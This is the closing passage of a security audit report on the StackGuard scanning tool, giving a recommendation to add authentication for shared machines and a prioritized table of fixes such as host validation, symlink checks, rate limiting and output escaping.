If StackGuard is ever deployed on a shared machine (VM, Docker container, CI runner), the absence of authentication means any local user can access any scan. Adding HTTP Basic Auth or a simple bearer token (generated at startup, shown to the user) would prevent cross-user access without significant complexity.

---

## 5. Prioritized Fix Roadmap

| Priority | ID(s) | Action | Effort |
|----------|-------|--------|--------|
| P0 — Ship Today | C-1 | Add `validate_host` before_request hook | 5 lines |
| P0 — Ship Today | C-2 | Add post-extraction symlink check | 10 lines |
| P1 — This Week | H-4 | Add Flask-Limiter + session cap | 15 lines |
| P1 — This Week | H-5 | Restrict local_path to home dir | 10 lines |
| P1 — This Week | H-6 | Bind scan ownership to session | 20 lines |
| P1 — This Week | H-7 | Sanitize exception messages | 5 lines |
| P2 — Next Sprint | H-3 | Fix "Local Only" badge / add opt-in warning | UI + copy |
| P2 — Next Sprint | M-8 | Add missing CSP directives | 3 lines |
| P2 — Next Sprint | M-9/10 | Apply esc() to all innerHTML attributes | 5 lines |
| P3 — Hardening | M-11 | Remove git subprocess | 10 lines |
| P3 — Hardening | L-15 through L-23 | Apply individual low-severity fixes | Various |
| Long-term | SD-3 | Separate scanner into least-privilege subprocess | Major refactor |

---

*Report generated April 28, 2026 — StackGuard v1.1.0*  
*All findings based on source code analysis of https://github.com/marez8505/stackguard*
